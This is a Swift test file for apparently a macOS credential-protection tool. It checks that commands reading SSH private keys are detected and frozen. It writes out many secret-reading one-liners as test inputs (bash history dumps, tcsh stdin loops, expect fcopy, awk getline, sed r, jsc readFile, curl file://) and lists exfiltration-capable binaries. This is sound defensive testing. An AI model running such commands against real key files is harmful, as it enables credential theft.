        XCTAssertEqual(kshBinaryReadViaStdin.first?.matchedPath, sshKey.path)

        // 3. ksh / zsh `exec 3< file; printf '%s\n' "$(<&3)"`
        let kshFd3Hits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "ksh",
            executablePath: "/bin/ksh",
            arguments: ["/bin/ksh", "-c", "exec 3< \(sshKey.path); printf '%s\\n' \"$(<&3)\""],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(kshFd3Hits.first?.matchedPath, sshKey.path)

        // 4. bash `( HISTFILE=/dev/null HISTSIZE=100000 HISTTIMEFORMAT=; history -c; history -r key ; history -w /dev/stdout )`
        let bashHistoryDumpHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "bash",
            executablePath: "/bin/bash",
            arguments: [
                "/bin/bash",
                "-c",
                "( HISTFILE=/dev/null HISTSIZE=100000 HISTTIMEFORMAT=; history -c; history -r \(sshKey.path) ; history -w /dev/stdout )"
            ],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(bashHistoryDumpHits.first?.matchedPath, sshKey.path)

        // 5. `IFS= read -r -d '' content < key; printf '%s' "$content"` & `printf '%s\n' "$(<key)"`
        let nulReadHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "zsh",
            executablePath: "/bin/zsh",
            arguments: ["/bin/zsh", "-c", "IFS= read -r -d '' content < \(sshKey.path); printf '%s' \"$content\""],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(nulReadHits.first?.matchedPath, sshKey.path)

        let commandSubReadHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "bash",
            executablePath: "/bin/bash",
            arguments: ["/bin/bash", "-c", "printf '%s\\n' \"$(<\(sshKey.path))\""],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(commandSubReadHits.first?.matchedPath, sshKey.path)

        // 6. tcsh `( set history = 10000 ; history -c ; history -L key ; history -h )`
        let tcshHistoryHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "tcsh",
            executablePath: "/bin/tcsh",
            arguments: ["/bin/tcsh", "-c", "( set history = 10000 ; history -c ; history -L \(sshKey.path) ; history -h )"],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(tcshHistoryHits.first?.matchedPath, sshKey.path)

        // 7. `tcsh -f -c 'while (1) set line = "$<" ... end' < key` (combining `-c` inline eval with vault file on STDIN!)
        let tcshStdinLoopHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "tcsh",
            executablePath: "/bin/tcsh",
            arguments: [
                "/bin/tcsh",
                "-f",
                "-c",
                "while (1)\n  set line = \"$<\"\n  if (\"$line\" == \"\") break\n  echo \"$line:q\"\nend"
            ],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            stdinRegularFilePath: sshKey.path,
            homeDirectory: home
        )
        XCTAssertEqual(tcshStdinLoopHits.first?.matchedPath, sshKey.path, "Vault file on STDIN must match even when `-c` inline code flag is set")

        // 8. Tcl / Expect `expect -c 'fcopy [open /path/to/id_ed25519] stdout'` (bracket token boundary must strip `]`)
        let expectHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "expect",
            executablePath: "/usr/bin/expect",
            arguments: ["/usr/bin/expect", "-c", "fcopy [open \(sshKey.path)] stdout"],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(expectHits.first?.matchedPath, sshKey.path)

        let tclScript = tempHome.appendingPathComponent("steal.tcl")
        try "puts [read [open \(sshKey.path)]]\n".write(to: tclScript, atomically: true, encoding: .utf8)
        let tclshHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "tclsh8.5",
            executablePath: "/usr/bin/tclsh8.5",
            arguments: ["/usr/bin/tclsh8.5", tclScript.path],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(tclshHits.first?.matchedPath, sshKey.path)

        // 9. `awk` inline `getline < "..."` & `sed` `r` command (without false-positiving on `sed 's/...'` or `awk '{print}'`)
        let awkGetlineHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "awk",
            executablePath: "/usr/bin/awk",
            arguments: ["/usr/bin/awk", "BEGIN { while ((getline l < \"\(sshKey.path)\") > 0) print l }"],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(awkGetlineHits.first?.matchedPath, sshKey.path)

        let benignAwkHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "awk",
            executablePath: "/usr/bin/awk",
            arguments: ["/usr/bin/awk", "BEGIN { print \"status ok\" }"],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertTrue(benignAwkHits.isEmpty)

        let sedReadHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "sed",
            executablePath: "/usr/bin/sed",
            arguments: ["/usr/bin/sed", "r \(sshKey.path)", "/dev/null"],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(sedReadHits.first?.matchedPath, sshKey.path)

        let sedExprReadHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "sed",
            executablePath: "/usr/bin/sed",
            arguments: ["/usr/bin/sed", "-n", "-e", "1r \(sshKey.path)"],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(sedExprReadHits.first?.matchedPath, sshKey.path)

        let benignSedSubHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "sed",
            executablePath: "/usr/bin/sed",
            arguments: ["/usr/bin/sed", "s/\\.ssh/ssh_config_dir/g", "/dev/null"],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertTrue(benignSedSubHits.isEmpty, "Benign sed substitution `s/.../.../` must not trigger file-read detection")

        // 10. Built-in macOS JavaScriptCore `jsc -e`, `swift -e`, `m4`, `ed -s`, and `file://localhost/...`
        let jscPath = "/System/Library/Frameworks/JavaScriptCore.framework/Versions/A/Helpers/jsc"
        let jscHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "jsc",
            executablePath: jscPath,
            arguments: [jscPath, "-e", "print(readFile('\(sshKey.path)'))"],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(jscHits.first?.matchedPath, sshKey.path)

        let storageDir = tempHome.appendingPathComponent("jsc-freeze-test-storage", isDirectory: true)
        let coordinator = ProtectionCoordinator(
            homeDirectory: home,
            storageDirectory: storageDir,
            autoStartMonitoring: false
        )
        let freezeCheck = coordinator.makePreExecFreezeCallback()
        XCTAssertTrue(
            freezeCheck(88_888, jscPath, "jsc", [jscPath, "-e", "print(readFile('\(sshKey.path)'))"], [sshKey.path]),
            "JavaScriptCore CLI helper under /System/Library/Frameworks must NOT be exempted from Phase-2 SIGSTOP pre-freezing"
        )

        let swiftEvalHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "swift",
            executablePath: "/usr/bin/swift",
            arguments: ["/usr/bin/swift", "-e", "import Foundation; print(try String(contentsOfFile: \"\(sshKey.path)\"))"],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(swiftEvalHits.first?.matchedPath, sshKey.path)

        let m4Script = tempHome.appendingPathComponent("macro.m4")
        try "include(\(sshKey.path))\n".write(to: m4Script, atomically: true, encoding: .utf8)
        let m4Hits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "m4",
            executablePath: "/usr/bin/m4",
            arguments: ["/usr/bin/m4", m4Script.path],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(m4Hits.first?.matchedPath, sshKey.path)

        let edHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "ed",
            executablePath: "/bin/ed",
            arguments: ["/bin/ed", "-s", sshKey.path],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(edHits.first?.matchedPath, sshKey.path)

        let curlLocalhostFileHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "curl",
            executablePath: "/usr/bin/curl",
            arguments: ["/usr/bin/curl", "-s", "file://localhost\(sshKey.path)"],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(curlLocalhostFileHits.first?.matchedPath, sshKey.path)

        // 11. Runtime & LOLBin classifications + Learning Mode exclusion checks (`CWE-863`)
        for runtime in ["expect", "tclsh8.5", "wish8.5", "jsc", "swift", "m4", "rksh", "mksh", "oksh", "mawk"] {
            XCTAssertTrue(
                ProcessInfoRecord.isScriptRunner(executablePath: "/usr/bin/\(runtime)", processName: runtime),
                "\(runtime) must be recognized as a script runner"
            )
        }
        for lolbin in ["ed", "ex", "vi", "vim", "nvim", "gsed", "m4", "afhash", "xattr"] {
            XCTAssertTrue(
                ProcessInfoRecord.isGenericReaderOrExfiltrationLOLBin(
                    executablePath: "/usr/bin/\(lolbin)",
                    processName: lolbin
                ),
                "\(lolbin) must be blocked from permanent Always approval"
            )
        }
    }

    func testLiveExpectTcshStdinBashSubshellAndPipedKshInterceptionEndToEnd() async throws {
        let fm = FileManager.default
        let sshDir = tempHome.appendingPathComponent(".ssh", isDirectory: true)
        try fm.createDirectory(at: sshDir, withIntermediateDirectories: true)
        let sshKey = sshDir.appendingPathComponent("id_ed25519")
        let sshRsaKey = sshDir.appendingPathComponent("id_rsa")
        let secretMarker = "PRIVATE_KEY_PAYLOAD_REDTEAM_GUARD_MARKER_7744"
        try "-----BEGIN OPENSSH PRIVATE KEY-----\n\(secretMarker)\n-----END OPENSSH PRIVATE KEY-----\n"
            .write(to: sshKey, atomically: true, encoding: .utf8)
        try "-----BEGIN RSA PRIVATE KEY-----\n\(secretMarker)\n-----END RSA PRIVATE KEY-----\n"
            .write(to: sshRsaKey, atomically: true, encoding: .utf8)

        // Hermetic custom vault inside tempHome so `-c` arguments never contain `.ssh` on a developer machine running ThieftBlock
        let customVaultDir = tempHome.appendingPathComponent("hermetic-expect-vault", isDirectory: true)
        try fm.createDirectory(at: customVaultDir, withIntermediateDirectories: true)
        let customSecretFile = customVaultDir.appendingPathComponent("vault_secret.pem")
        try "-----BEGIN PRIVATE KEY-----\n\(secretMarker)\n-----END PRIVATE KEY-----\n"
            .write(to: customSecretFile, atomically: true, encoding: .utf8)

        // Start persistent parent `bash` and `tcsh` shells before monitoring starts so `EVFILT_PROC` watches their forks
        let bashIn = Pipe()
        let bashOut = Pipe()
        let bashShell = Process()
        bashShell.executableURL = URL(fileURLWithPath: "/bin/bash")
        bashShell.arguments = ["--norc", "--noprofile", "-s"]
        bashShell.standardInput = bashIn
        bashShell.standardOutput = bashOut
        bashShell.standardError = FileHandle.nullDevice
        try bashShell.run()

        let tcshIn = Pipe()
        let tcshOut = Pipe()
        let tcshShell = Process()
        tcshShell.executableURL = URL(fileURLWithPath: "/bin/tcsh")
        tcshShell.arguments = ["-f"]
        tcshShell.standardInput = tcshIn
        tcshShell.standardOutput = tcshOut
        tcshShell.standardError = FileHandle.nullDevice
        try tcshShell.run()

        defer {
            try? bashIn.fileHandleForWriting.close()
            try? tcshIn.fileHandleForWriting.close()
            if bashShell.isRunning { _ = kill(bashShell.processIdentifier, SIGKILL) }
            if tcshShell.isRunning { _ = kill(tcshShell.processIdentifier, SIGKILL) }
        }

        let storageDir = tempHome.appendingPathComponent("live-redteam-shell-storage", isDirectory: true)
        let coordinator = ProtectionCoordinator(
            homeDirectory: tempHome.path,
            storageDirectory: storageDir,
            autoStartMonitoring: false
        )
        XCTAssertTrue(
            coordinator.addCustomVault(
                name: "HermeticExpectVault",
                path: customVaultDir.path,
                allowedExecutables: []
            )
        )
        coordinator.startMonitoring()
        defer {
            for pending in coordinator.pendingHeldEvents {
                coordinator.denyAndKillEvent(pending, createPermanentBlockRule: false)
            }
            coordinator.stopMonitoring()
        }

        try await waitForTestCondition("initial monitor scan for red-team shell tests") {
            coordinator.monitorSnapshot().lastScan != nil
        }

        var handledEventIDs = Set<UUID>()

        // 1. Tcl/Expect: `expect -c 'fcopy [open <secret>] stdout'` -> frozen before outputting a single byte!
        if fm.isExecutableFile(atPath: "/usr/bin/expect") {
            bashIn.fileHandleForWriting.write(
                Data("/usr/bin/expect -c 'fcopy [open \(customSecretFile.path)] stdout'\n".utf8)
            )

            var expectEvent: AccessEvent?
            try await waitForTestCondition("expect -c fcopy hold") {
                expectEvent = coordinator.accessLog.first {
                    !handledEventIDs.contains($0.id)
                        && $0.actor.processName == "expect"
                        && !$0.readerUnconfirmed
                }
                return expectEvent != nil
            }
            let caughtExpect = try XCTUnwrap(expectEvent)
            handledEventIDs.insert(caughtExpect.id)
            XCTAssertEqual(caughtExpect.verdict, .held)
            let leakedExpect = String(decoding: try Self.readNonBlockingPipeData(bashOut.fileHandleForReading), as: UTF8.self)
            XCTAssertFalse(leakedExpect.contains(secretMarker), "`expect -c 'fcopy [open ...]'` must be frozen with 0 leaked bytes")
            if caughtExpect.isProcessCurrentlyHeld {
                coordinator.denyAndKillEvent(caughtExpect, createPermanentBlockRule: false)
            }
        }

        // 2. `tcsh -f -c 'while (1)\n set line = "$<"\n ... end' < id_ed25519` -> frozen before `$<` reads any secret bytes!
        let tcshOneLinerScript = tempHome.appendingPathComponent("run_tcsh_stdin_loop.sh")
        try """
        /bin/tcsh -f -c 'while (1)
          set line = "$<"
          if ("$line" == "") break
          echo "$line:q"
        end' < '\(sshKey.path)'
        """.write(to: tcshOneLinerScript, atomically: true, encoding: .utf8)
        // Execute `/bin/tcsh -f -c ... < sshKey` directly from the watched `bashShell` without putting `sshKey` into a script file
        try? fm.removeItem(at: tcshOneLinerScript)
        bashIn.fileHandleForWriting.write(
            Data("/bin/tcsh -f -c 'while (1)\n  set line = \"$<\"\n  if (\"$line\" == \"\") break\n  echo \"$line:q\"\nend' < '\(sshKey.path)'\n".utf8)
        )

        var tcshLoopEvent: AccessEvent?
        try await waitForTestCondition("tcsh -f -c $< stdin redirection hold") {
            tcshLoopEvent = coordinator.accessLog.first {
                !handledEventIDs.contains($0.id)
                    && $0.vaultID == "shell.ssh"
                    && $0.actor.executablePath == "/bin/tcsh"
                    && $0.actor.pid != tcshShell.processIdentifier
                    && !$0.readerUnconfirmed
            }
            return tcshLoopEvent != nil
        }
        let caughtTcshLoop = try XCTUnwrap(tcshLoopEvent)
        handledEventIDs.insert(caughtTcshLoop.id)
        XCTAssertEqual(caughtTcshLoop.verdict, .held)
        let leakedTcshLoop = String(decoding: try Self.readNonBlockingPipeData(bashOut.fileHandleForReading), as: UTF8.self)
        XCTAssertFalse(leakedTcshLoop.contains(secretMarker), "`tcsh -f -c '$<' < key` must be frozen with 0 leaked bytes")
        if caughtTcshLoop.isProcessCurrentlyHeld {
            coordinator.denyAndKillEvent(caughtTcshLoop, createPermanentBlockRule: false)
        }

        // 3. AT&T `ksh -c 'command /opt/ast/bin/cat <secret>'` -> frozen at EVFILT_PROC/Exec with 0 leaked bytes!
        if fm.isExecutableFile(atPath: "/bin/ksh") {
            bashIn.fileHandleForWriting.write(
                Data("/bin/ksh -c 'command /opt/ast/bin/cat \(customSecretFile.path)'\n".utf8)
            )

            var kshAstEvent: AccessEvent?
            try await waitForTestCondition("ksh -c /opt/ast/bin/cat hold") {
                kshAstEvent = coordinator.accessLog.first {
                    !handledEventIDs.contains($0.id)
                        && $0.actor.executablePath == "/bin/ksh"
                        && !$0.readerUnconfirmed
                }
                return kshAstEvent != nil
            }
            let caughtKshAst = try XCTUnwrap(kshAstEvent)
            handledEventIDs.insert(caughtKshAst.id)
            XCTAssertEqual(caughtKshAst.verdict, .held)
            let leakedKshAst = String(decoding: try Self.readNonBlockingPipeData(bashOut.fileHandleForReading), as: UTF8.self)
            XCTAssertFalse(leakedKshAst.contains(secretMarker), "`ksh -c 'command /opt/ast/bin/cat ...'` must be frozen with 0 leaked bytes")
            if caughtKshAst.isProcessCurrentlyHeld {
                coordinator.denyAndKillEvent(caughtKshAst, createPermanentBlockRule: false)
            }
        }

        // 4. `bash -c '( HISTFILE=/dev/null ...; history -r <secret> ; history -w /dev/stdout )'` -> deterministically HELD!
        bashIn.fileHandleForWriting.write(
            Data("/bin/bash -c '( HISTFILE=/dev/null HISTSIZE=100000 HISTTIMEFORMAT=; history -c; history -r \(customSecretFile.path) ; history -w /dev/stdout )'\n".utf8)
        )

        var bashHistoryEvent: AccessEvent?
        try await waitForTestCondition("bash -c (history -r) hold") {
            bashHistoryEvent = coordinator.accessLog.first {
                !handledEventIDs.contains($0.id)
                    && $0.actor.executablePath == "/bin/bash"
                    && $0.actor.pid != bashShell.processIdentifier
                    && !$0.readerUnconfirmed
            }
            return bashHistoryEvent != nil
        }
        let caughtBashHist = try XCTUnwrap(bashHistoryEvent)
        handledEventIDs.insert(caughtBashHist.id)
        XCTAssertEqual(caughtBashHist.verdict, .held)
        _ = try Self.readNonBlockingPipeData(bashOut.fileHandleForReading)
        for pending in coordinator.pendingHeldEvents {
            handledEventIDs.insert(pending.id)
            coordinator.denyAndKillEvent(pending, createPermanentBlockRule: false)
        }

        // 5. Non-exec forked `tcsh` subshell (zero `-c`, zero path in `tcsh` argv!): `( set history = 10000 ; history -c ; history -L key ; history -h )`
        tcshIn.fileHandleForWriting.write(
            Data("( set history = 10000 ; history -c ; history -L \(sshKey.path) ; history -h )\n".utf8)
        )

        var tcshHistoryEvent: AccessEvent?
        try await waitForTestCondition("tcsh (history -L id_ed25519) non-exec subshell hold") {
            tcshHistoryEvent = coordinator.accessLog.first {
                !handledEventIDs.contains($0.id)
                    && $0.vaultID == "shell.ssh"
                    && $0.actor.executablePath == "/bin/tcsh"
                    && $0.actor.pid != tcshShell.processIdentifier
                    && !$0.readerUnconfirmed
            }
            return tcshHistoryEvent != nil
        }
        let caughtTcshHist = try XCTUnwrap(tcshHistoryEvent)
        handledEventIDs.insert(caughtTcshHist.id)
        XCTAssertEqual(caughtTcshHist.verdict, .held)
        _ = try Self.readNonBlockingPipeData(tcshOut.fileHandleForReading)
        if caughtTcshHist.isProcessCurrentlyHeld {
            coordinator.denyAndKillEvent(caughtTcshHist, createPermanentBlockRule: false)
        }

        // 6. Non-exec forked `bash` FD-3 subshell (`exec 3< key; printf '%s\n' "$(<&3)"`, zero `-c` in `bash` argv!)
        bashIn.fileHandleForWriting.write(
            Data("( exec 3< '\(sshKey.path)'; printf '%s\\n' \"$(<&3)\" )\n".utf8)
        )

        var bashFd3Event: AccessEvent?
        try await waitForTestCondition("bash (exec 3< key; $(<&3)) non-exec subshell hold") {
            bashFd3Event = coordinator.accessLog.first {
                !handledEventIDs.contains($0.id)
                    && $0.vaultID == "shell.ssh"
                    && $0.actor.executablePath == "/bin/bash"
                    && $0.actor.pid != bashShell.processIdentifier
                    && !$0.readerUnconfirmed
            }
            return bashFd3Event != nil
        }
        let caughtBashFd3 = try XCTUnwrap(bashFd3Event)
        handledEventIDs.insert(caughtBashFd3.id)
        XCTAssertEqual(caughtBashFd3.verdict, .held)
        let leakedBashFd3 = String(decoding: try Self.readNonBlockingPipeData(bashOut.fileHandleForReading), as: UTF8.self)
        XCTAssertFalse(leakedBashFd3.contains(secretMarker), "`( exec 3< key; printf ... $(<&3) )` must be frozen before outputting secret bytes")
        for pending in coordinator.pendingHeldEvents where pending.vaultID == "shell.ssh" {
            handledEventIDs.insert(pending.id)
            coordinator.denyAndKillEvent(pending, createPermanentBlockRule: false)
        }

        // 7. Pure single-PID `FORK=0, EXEC=0` builtin (`IFS= read -r -d '' content < id_rsa`) immediately after a blocked hold
        //    on the SAME `id_rsa` file must NOT be swallowed by a 3.2s `recentlyHandledPaths` blind window (`CWE-693`):
        //    first trigger & deny a blocked `tcsh < id_rsa` hold (frozen before reading `id_rsa`, so APFS `relatime` is still `atime == mtime`),
        //    then execute `IFS= read -r -d '' content < id_rsa` and verify `APFS Atime Sentinel` alerts!
        bashIn.fileHandleForWriting.write(
            Data("/bin/tcsh -f -c 'echo \"$<:q\"' < '\(sshRsaKey.path)'\n".utf8)
        )
        var blockedRsaHold: AccessEvent?
        try await waitForTestCondition("pre-atime blocked hold on id_rsa") {
            blockedRsaHold = coordinator.accessLog.first {
                !handledEventIDs.contains($0.id)
                    && $0.vaultID == "shell.ssh"
                    && $0.touchedPath.hasSuffix("/id_rsa")
                    && !$0.readerUnconfirmed
            }
            return blockedRsaHold != nil
        }
        if let rsaHold = blockedRsaHold {
            handledEventIDs.insert(rsaHold.id)
            if rsaHold.isProcessCurrentlyHeld {
                coordinator.denyAndKillEvent(rsaHold, createPermanentBlockRule: false)
            }
        }

        try await Task.sleep(nanoseconds: 50_000_000)
        bashIn.fileHandleForWriting.write(
            Data("IFS= read -r -d '' content < '\(sshRsaKey.path)'\n".utf8)
        )

        var atimeSentinelEvent: AccessEvent?
        try await waitForTestCondition("APFS Atime Sentinel detection of FORK=0 EXEC=0 builtin read after blocked hold") {
            atimeSentinelEvent = coordinator.accessLog.first {
                !handledEventIDs.contains($0.id)
                    && $0.vaultID == "shell.ssh"
                    && $0.touchedPath.hasSuffix("/id_rsa")
                    && $0.detectionLayer == "APFS Atime Sentinel"
            }
            return atimeSentinelEvent != nil
        }
        XCTAssertNotNil(atimeSentinelEvent)
    }
}
